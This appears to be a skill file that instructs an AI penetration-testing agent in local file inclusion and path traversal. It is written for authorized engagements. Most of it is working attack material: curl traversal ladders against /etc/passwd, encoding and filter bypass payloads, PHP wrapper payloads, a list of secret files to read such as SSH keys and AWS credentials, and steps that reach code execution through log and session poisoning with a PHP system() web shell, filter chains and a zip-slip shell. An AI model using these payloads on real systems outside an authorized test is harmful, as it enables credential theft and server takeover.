---
name: lfi-traversal
description: "Invoke skill when the engagement authorizes file inclusion and path traversal testing: traversal depth and encoding bypass, wrapper and filter chains, log and session poisoning to RCE, and file-read impact assessment."
---

# LFI and Path Traversal

Companion to `api-security`. Standing finding quality gates apply — a `../` that returns a different page is not proof; a file whose content you can read is.

## Boundaries

- Read-only first. `/etc/passwd` (Linux) or `C:\Windows\win.ini` (Windows) is the confirmation file — small, stable, unmistakable.
- Log poisoning writes to a log the app already owns; that is in bounds. Writing to a webroot needs a writable directory and is a separate step.
- Do not read large files (`/var/log/syslog` on a busy host) without a `head`/range limit.

## Phase 1: find the sink

- `file=`, `path=`, `page=`, `include=`, `template=`, `view=`, `doc=`, `download=`, `img=`, `lang=`, `module=`
- Download and preview endpoints, PDF/image renderers, theme/language switchers
- `?page=about` style routers that map a name to a file
- Archive extraction paths (zip-slip), backup restore, plugin loaders
- Any parameter whose value looks like a filename or a relative path

## Phase 2: confirm traversal

```bash
# baseline
curl -s "https://host/view?file=about"

# depth ladder — stop at the first hit
curl -s "https://host/view?file=../../../../etc/passwd"
curl -s "https://host/view?file=../../../../../etc/passwd"
curl -s "https://host/view?file=/etc/passwd"
```

Windows: `..\..\..\..\windows\win.ini`, `C:\windows\win.ini`, `....\\....\\windows\\win.ini`.

A hit is `root:x:0:0` or `[fonts]` in the body.

## Phase 3: bypass the filter

- Encoding: `%2e%2e%2f`, `%2e%2e/`, `..%2f`, `..%252f` (double), `%c0%ae%c0%ae%c0%af` (overlong)
- Prefix/suffix stripping: `....//....//etc/passwd`, `..;/..;/`, `..././`
- Absolute path when relative is blocked: `/etc/passwd`, `file:///etc/passwd`
- Null byte for a forced extension: `../../etc/passwd%00.png` (old PHP)
- Extension appended: try the path with and without the expected suffix
- Base directory escape: `./`, then depth; if a prefix is prepended, start with `/`

## Phase 4: escalate to read

- PHP wrappers: `php://filter/convert.base64-encode/resource=index.php` (source disclosure without execution), `php://filter/zlib.deflate/...`, `data://text/plain;base64,...`, `expect://id`
- Source disclosure is the highest-value read: it exposes credentials, DB hosts, and further sinks
- Config and secret files: `.env`, `config.php`, `wp-config.php`, `application.yml`, `settings.py`, `~/.ssh/id_rsa`, `~/.aws/credentials`, `/proc/self/environ`
- Log locations for poisoning: `/var/log/apache2/access.log`, `/var/log/nginx/access.log`, `/var/log/auth.log`, `/proc/self/fd/2`

## Phase 5: escalate to execution

Only when the engagement covers RCE:

- **Log poisoning**: send a request whose `User-Agent` is `<?php system($_GET['c']); ?>`, then include the access log with `&c=id`
- **Session poisoning**: write the payload into a session value, include `/var/lib/php/sessions/sess_<id>`
- **`/proc/self/environ`**: payload in `User-Agent`, include the file
- **PHP filter chain RCE** (no file write needed): a `php://filter/convert.iconv...` chain that synthesizes `<?=system(...)?>` — use when only `php://filter` is allowed
- **Zip-slip**: an archive entry named `../../shell.php` extracted into the webroot

## Completion self-check

- [ ] The traversal payload that worked is recorded verbatim
- [ ] File content captured, not just a size change
- [ ] The filter that was bypassed is named
- [ ] Impact stated: what was read (secrets? source?) and whether execution was reached
- [ ] Absolute vs relative, and the depth, are both recorded

## Worker checklist

- [ ] Baseline response saved before the first traversal
- [ ] Depth ladder run in order, stopped at the first hit
- [ ] `head -c 2000` on any large file
- [ ] Wrapper support tested (`php://filter`) before assuming plain read only
- [ ] Log-poison payload sent before including the log, and the log path confirmed readable first
- [ ] `report_finding` only after content came back

## Penetration testing checklist

- [ ] Every filename-shaped parameter enumerated
- [ ] Relative, absolute, and encoded traversal all tried
- [ ] Prefix/suffix stripping bypasses tried
- [ ] Wrapper support determined
- [ ] Source and secret files read where present
- [ ] Execution path attempted (log/session/proc poisoning, filter chain, zip-slip)
- [ ] Evidence carries the payload, the file content, and the blocked defenses
